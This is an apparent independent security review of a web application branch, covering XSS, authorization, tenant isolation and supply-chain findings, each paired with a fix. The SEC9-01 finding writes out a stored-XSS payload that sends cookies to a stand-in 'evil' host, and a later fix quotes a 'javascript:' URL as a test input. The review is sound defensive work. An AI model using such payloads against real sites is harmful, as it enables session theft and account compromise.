# Prompt 09 — Independent security and privacy review

- **Scope:** branch `prompt/09-design-system-ui`. This covers the committed changes (`git diff origin/main...HEAD`), the uncommitted working-tree changes and the untracked files (`docs/evidence/PROMPT_16/` excluded).
- **Reviewer:** security-engineer (independent of the implementing agent)
- **Date:** 2026-12-01
- **Requirements:** UI-01, UI-02, UI-03, SEC-08 (output encoding), SEC-09 (friendly errors), TEN-03 (tenant isolation), AUZ-* (server-side authorization, §16.2–§16.4, §8.7.3)
- **Architecture:** §8.7.3, §16.2–§16.4, §18, §24 ("never place personal data in URLs"), §30.1–§30.5 (§30.4: confirmation, then server authorization)
- **Method:** I read the code and git diffs and checked the vendored package dist files. I did not run the Docker stacks or the scanners, because another job is using them. Gitleaks, Trivy and `npm audit` must run in `make scan` before merge (SEC-07).

## Verdict: **Request changes**

The dashboard authorization model is sound. It combines group, own-domain permission, feature state and assignment/geographic scope, and it fails closed. Both Livewire widgets authorize on mount and on hydrate. `ShellComposer` cannot show another domain's menu or identity. The gallery is gated on registration, on the controller and on the demo component's mount, hydrate and bulk paths.

One blocking issue remains. The shared `<x-alt.confirm>` component passes its title and button captions to SweetAlert2 parameters that SweetAlert2 renders as HTML. That breaks §10 of the prompt ("text not html") and gives every future screen a stored-XSS sink. Several should-fix items cover the `DataTable` base class and test coverage.

## Findings

### SEC9-01 — Blocking — SweetAlert2 renders the confirm title and button captions as HTML
- **Where:** `resources/js/ui/confirm.js:25` (`title`), `:29` (`confirmButtonText`), `:30` (`cancelButtonText`). Fed by `resources/views/components/alt/confirm.blade.php:8-9` (data attributes) and `resources/views/livewire/ui/data-table.blade.php:45`.
- **Evidence:** in `node_modules/sweetalert2/dist/sweetalert2.esm.js` (11.26.25):
  - `renderTitle` calls `parseHtmlToContainer(params.title, …)` (line 1892).
  - Buttons use `setInnerHtml(button, params[...ButtonText])` (line 1010).
  - `setInnerHtml` parses with `DOMParser` and appends the nodes to the live document. Event-handler attributes on nodes such as `<img src=x onerror=…>` therefore run once the nodes are adopted.
  - Only `text` (`textContent`, line 1451) and `titleText` (`innerText`) are text.
  - The code comment "text, never html" is true only for the body.
- **Scenario:** a screen in a later prompt writes `<x-alt.confirm :title="'Delete '.$class->name.'?'" confirm-text="Yes, delete {{ $class->name }}">`. The gallery already shows this pattern ("Yes, delete Grade 10C"), as does the component's own docblock ("Deactivate Library?"). A school user who can name a class, fee, subject or student enters `<img src=x onerror=fetch('//evil/'+document.cookie)>`. Blade escapes it into the `data-` attribute, `dataset` decodes it, and SweetAlert2 injects it into the DOM. This is stored XSS against the administrator who confirms. The session cookie is HttpOnly, but the attacker can still drive `$wire.call` on any component on the page, approvals included. No Content-Security-Policy mitigates this (SEC9-08).
- **Fix:**
  1. Pass `titleText: title` instead of `title`.
  2. For the button captions, pass HTML-escaped strings (a small `escapeHtml()` helper in `confirm.js`), or set them in `didRender` with `textContent`.
  3. Never forward `html`, `footer`, `iconHtml` or `*ButtonText` from data attributes unescaped.
  4. Add a Playwright test on the gallery: a confirm whose title and button texts contain `<img src=x onerror="window.__xss=1">`. Assert that `window.__xss` is undefined and that the literal text is visible.
  5. Add a unit or arch assertion that `confirm.js` never passes `title:` or unescaped `*ButtonText` to `Swal.fire`.

### SEC9-02 — Should fix — `DataTable` does not force subclasses to authorize the component
- **Where:** `app/Livewire/Ui/DataTable.php:31-50`. The docblock at line 24 says "The component authorizes in mount() … (AuthorizesComponent / FeatureGatedComponent)", but nothing enforces it.
- **Scenario:** Prompts 12 to 23 will add many list screens (students, fees, staff) as `DataTable` subclasses. A subclass that forgets `AuthorizesComponent` is a public `/livewire/update` endpoint: `rows()` re-runs on every update (search, sort, page) for anyone holding a snapshot of the page. The route middleware protects only the first page load and the persistent middleware. A revoked permission or a lost assignment would not stop later requests. No arch test requires Livewire components to use `AuthorizesComponent`. `tests/Arch/FeatureGatedComponentsTest.php` checks only writability, and only under `app/Modules` and `tests/Fixtures`.
- **Fix:** make the base fail closed. Either `use AuthorizesComponent;` in `DataTable` (so every concrete subclass must implement `authorizeComponent()`), or declare an abstract `authorizeView(): bool` called from `mountDataTable` and `hydrateDataTable`. Add an arch test: every concrete `Livewire\Component` under `app/` uses `AuthorizesComponent`, or appears in an explicit allow-list with a reason (sign-in screens, `DemoTable` with its environment guard).

### SEC9-03 — Should fix — Bulk actions are not refused in Read-only feature state, and the arch test skips inherited actions
- **Where:** `app/Livewire/Ui/DataTable.php:150-168` (`runBulk`) and `tests/Arch/FeatureGatedComponentsTest.php`. The test skips methods whose declaring class is not the scanned class, and it does not scan `app/Livewire`.
- **Scenario:** a feature-gated table (for example Fees in Read-only, §8.7.4) inherits `runBulk` from the abstract base. `hydrateFeatureGatedComponent` permits `View` in Read-only, so the action runs unless each subclass remembers to call `requireWritable()` in `handleBulk`. The Prompt 08 control (SEC8-S3) is bypassed through inheritance.
- **Fix:**
  - In `runBulk`, before `authorizeBulk`, call `$this->requireWritable()` when the class uses `FeatureGatedComponent`. Alternatively, make the call a mandatory, abstract `assertWritable()` step.
  - Extend the arch test to inherited public methods of concrete classes and to the `app/Livewire` directory.
  - Add a test: a feature-gated table fixture in Read-only, `call('runBulk', …)` is refused and `handleBulk` is never reached.

### SEC9-04 — Should fix — `SetupChecklist::set()` does not bind the actor to the resolved school
- **Where:** `app/Modules/Dashboard/Setup/SetupChecklist.php:90-112` (`complete()` and `reopen()` accept any `Identity`).
- **Scenario:** a caller in a later prompt (for example a queued job, or a module running inside `SchoolScope::run()` for another school) completes a step while school B is resolved, with a school A identity or a central identity as the actor. The write lands in B's database and stores A's `completed_by_ref`. It is audited as a School-domain action by an identity that does not belong to B. This is a TEN-03 gap and an audit-integrity gap. No test covers it. `tests/Isolation/SetupChecklistIsolationTest.php` only checks that A's completion is invisible in B.
- **Fix:**
  1. In `set()`, require `$actor instanceof SchoolUser`, with `$actor->tenantId()` equal to the currently resolved tenant. Otherwise throw `AuthorizationException`.
  2. Add an isolation test: `Identities::in($b, fn () => complete('fees', $adminA))` throws, and B's table is unchanged.
  3. Add a test that a `CentralUser` actor is refused.

### SEC9-05 — Should fix — Authorization and isolation tests do not cover the hydrate path or the assignment queries
- **Where:** `tests/Feature/Dashboard/DashboardPagesTest.php:75-90`, `tests/Isolation/SetupChecklistIsolationTest.php`, `tests/Feature/Ui/DataTableTest.php:74`.
- **Gaps** (rule 10-tenancy: "every new endpoint, Livewire action … gets an A-vs-B isolation test"; rule 20-authorization: every Livewire request):
  1. Widget tests assert refusal only on mount. Missing: mount the widget while authorized, then revoke `config.manage` or `features.activate` (or switch the `dashboard` / `platform.features` feature off), then `->call('$refresh')` must be forbidden.
  2. No test shows a governance identity being refused by `FeatureOverviewWidget` (prompt focus: governance never sees platform data).
  3. No A-vs-B test for `GroupResolver::sponsorsAClass` and `WidgetVisibility::hasAssignment`. An active sponsor or class-subject assignment in school A must not produce the ClassSponsor group or teaching widgets when school B is resolved, including for a user id present in both.
  4. `DemoTable` is tested only for mount in `production`. Add a hydrate case: mount in `testing`, switch the environment, then `$refresh` and `runBulk` are refused.
- **Fix:** add these tests. Put item 3 in the `isolation` group.

### SEC9-06 — Should fix — Link components accept any URL scheme (`javascript:`)
- **Where:**
  - `resources/views/livewire/ui/data-table.blade.php:110` and `:139` (`$row['url']`)
  - `resources/views/components/alt/button.blade.php:16`
  - `resources/views/components/alt/dropdown-item.blade.php:4`
  - `resources/views/components/alt/breadcrumbs.blade.php` (`$url`)
- **Scenario:** Blade escaping does not neutralise `javascript:` in an `href`. A future table row or button that links to stored data (a school website, a document link, an alumni profile URL) gives script execution when clicked. The components claim to receive "pre-authorized data", but nothing checks the scheme.
- **Fix:** add one helper, for example `App\Support\Ui\SafeUrl::href(?string): ?string`. It allows only relative paths and `http`/`https` (plus `mailto`/`tel` where intended) and returns null otherwise, so the component renders text instead of a link. Use it in these components. Add a component test that `javascript:alert(1)` and `data:` URLs render no `href`.

### SEC9-07 — Nit — Dashboard placeholders can be switched on in any environment
- **Where:** `config/alt.php:233` (`env('ALT_UI_DEV_PLACEHOLDERS', …)`), `app/Modules/Dashboard/Widgets/WidgetVisibility.php:108-111`.
- **Scenario:** a stray `ALT_UI_DEV_PLACEHOLDERS=true` in staging or production shows "Coming in Prompt NN" cards to real users. No data leaks, because permission, feature and scope still apply. It does show non-working features (governance rule 4) and the internal prompt numbering.
- **Fix:** `placeholdersEnabled()` should also require `app()->environment(['local', 'testing'])`, the same pattern as `ComponentGalleryController::enabled()`. Add a test.

### SEC9-08 — Nit (pre-existing, tracked) — HTML pages send no Content-Security-Policy
- **Where:** the only CSP in the repository is the download sandbox (`app/Support/Files/DownloadFileController.php:55`). The ADR 0012 and prompt §10 claims of being "CSP-friendly" are therefore not verified by any header.
- **Notes:**
  - The Alpine bundled with standard Livewire evaluates `x-data` and `x-on` expressions with `new Function`, so a future CSP needs `'unsafe-eval'` or Livewire's CSP-safe build.
  - The error layout uses an inline `<style>`.
  - SEC9-01 currently has no defence in depth.
- **Fix:** record an open question or a risk-register entry for a site-wide CSP (§18) with the Alpine constraint stated. Prompt 09 should not claim CSP compliance beyond "no inline event handlers". I confirmed there are none, and no `javascript:` URLs in `resources/views` or `resources/js`.

### SEC9-09 — Nit — The writable Playwright snapshot mount lets the browser container write any file into the working tree
- **Where:** `compose.test.yaml:49`. The mount is active on every `make e2e` run, not only on `make e2e-update-snapshots`.
- **Scenario:** a compromised dependency in the browser container writes `tests/e2e/__snapshots__/x.spec.ts`. The folder is inside `testDir: 'tests/e2e'`, so the file runs on every later e2e run and can be committed by accident. This weakens the S-7 invariant ("cannot rewrite files that run on the host"). Its reach is limited, because no PHP suite scans `tests/e2e` (see `phpunit.xml`).
- **Fix:** do one of the following:
  - Add `testIgnore: '**/__snapshots__/**'` in `playwright.config.ts`, and a docs-integrity or pre-commit check that allows only `*.png` (and `.gitkeep`) in that folder.
  - Or mount the folder read-only for `make e2e` and writable only through an override used by `e2e-update-snapshots`.

  Also: the folder holds only `.gitkeep`, so the gallery baselines are not committed yet. Confirm that the visual test fails rather than self-baselining when `CI` is unset.

### SEC9-10 — Nit — Vendored SVGs are output raw and have no content check
- **Where:** `resources/views/components/alt/icon.blade.php:5` (`{!! $paths !!}`), `app/View/Components/Alt/Icon.php:35-67`.
- **Status:** safe today. The name is validated against `^[a-z0-9]+(?:-[a-z0-9]+)*$` (no path traversal). The source is only `resources/icons/lucide`. I scanned all 65 vendored files for `<script`, `foreignObject`, `on*=` and `href` and found none.
- **Fix:** add a unit test that every file in `resources/icons/lucide` contains only `path`, `circle`, `rect`, `line`, `polyline`, `polygon`, `ellipse` and `g` elements, with no `on*`, `href` or `style` attributes. A future `make icons` run after an upgrade would then fail loudly if the upstream package were tampered with.

### SEC9-11 — Nit — The "search never in URL" test checks only the base property
- **Where:** `tests/Feature/Ui/DataTableTest.php:69-72`.
- **Scenario:** a subclass adds `#[Url]` to `$search`, or defines `queryString()`, and puts learner names into URLs and access logs (§24).
- **Fix:** make it an arch test over all `DataTable` subclasses. It should check for no `#[Url]` on `search`/`filters`/`selected` and no `queryString` method or property.

## Verified, no finding
- **Dashboard authorization** (§30.2, §16.2–§16.4, §8.7.3):
  - `WidgetVisibility::allows` requires all of: not suspended; permission from the viewer's own domain catalog (`Permissions::has` looks up `PermissionCatalog::find($domain, $key)`); feature `view`; and scope.
  - Scope fails closed: no assignment, no geographic assignment at the right level, or no verified guardian link (`NoGuardianLinks`) hides the widget.
  - `DashboardGroup::allowsGuard` and the own-domain catalog keep platform widgets away from governance users, even where a key name is shared.
- **Livewire widgets:** `SetupChecklistWidget` and `FeatureOverviewWidget` use `AuthorizesComponent` and `FeatureGatedComponent` (mount and hydrate), on the correct guard (`school` / `platform`). `#[Lazy]` loads through `/livewire/update` with the persistent tenant, identity, MFA and feature middleware. The lazy placeholder holds no data. The widgets are read-only (no public actions).
- **`ShellComposer`:** the guard comes from the route name, never from input. It falls back to `Shell::guest()` unless the guard's user exists and `authGuard()` equals that guard. The menu comes from `DomainMenu::for($guard, $user)`. The domain switch is offered only on a VERIFIED link scoped by `tenant_id` and `opaque_ref`, and it is a POST form with `@csrf`. `DashboardController` takes `guard` from a route default (not overridable from the URI) and re-checks the identity's guard.
- **Gallery (`/dev/components`):**
  - The route is registered only when `ComponentGalleryController::enabled()` is true.
  - The controller aborts with 404 at runtime, so a route cache built in a test environment still refuses.
  - `DemoTable` is registered conditionally. Even though Livewire would auto-discover `App\Livewire\Ui\Gallery\DemoTable` by name, an update needs an APP_KEY-signed snapshot, and `hydrate()` and `authorizeBulk()` re-check the environment.
  - The gallery uses fictional data only and no database.
- **`DataTable` input handling:**
  - Sort only on declared sortable keys.
  - Filters only on declared filter keys and option values.
  - `perPage` limited to an allow-list.
  - Search trimmed and capped at 100 characters.
  - `selected` limited to strings of 64 characters or less, with deduplication.
  - `togglePage` re-reads ids from the server.
  - `authorizeBulk` and `handleBulk` throw by default (fail closed). An unknown action is a no-op.
  - Search is not bound to the URL. Pagination writes only `?page=`.
- **Toasts:** rendered with `x-text` only, with type allow-listed and length capped (`normaliseToast`). Flashed toasts pass through `@js` (hex-escaped). The Livewire failure toast shows fixed text plus only a regex-matched `ERR-…` reference, never the response body.
- **Error pages (SEC-09):** no internals. The reference appears only on the 500 page, when it is set.
- **`select-search`:** options and values go through `@js` and are rendered with `x-text`.
- **Confirm args:** `json_encode` of server values, attribute-escaped by Blade, then `JSON.parse` (data, not code). The action name is server-supplied. The confirmation is UX only: `runBulk` and other actions authorize on the server (§30.4).
- **Privacy:**
  - `setup_checklist_items.completed_by_ref` stores `opaqueRef()`, never a name.
  - The audit entry records only key and status.
  - The tenant migration is under `database/migrations/tenant/` and the model extends `TenantModel`.
  - No personal data in URLs, toasts or logs was introduced.
  - The display name appears only on the signed-in shell of the same user.
- **Supply chain (SEC-07, UI-01, D-64):**
  - `sweetalert2@11.26.25` (MIT, runtime) and `lucide-static@1.70.0` (ISC, dev) are pinned exactly, with `integrity` hashes in `package-lock.json`.
  - `confirm.js` imports `sweetalert2.esm.js` plus the CSS file (the build without injected styles).
  - I checked the 11.26.25 ESM dist for location- or language-conditional behaviour (the historical 11.4.9+ protestware) and found none. Repeat this check on every upgrade.
  - `scripts/sync-lucide-icons.mjs` copies a fixed allow-list from `node_modules`, with no network access and no execution.
  - `E2eIdentitySeeder` still refuses outside `testing`.

## Required before merge
- Fix SEC9-01 and add its regression test.
- Resolve SEC9-02 to SEC9-06, or record each as an accepted risk approved by AfroLandTech.
- Run `make scan` (Gitleaks, Trivy, composer and npm audit) and store the output in `docs/evidence/PROMPT_09/`.
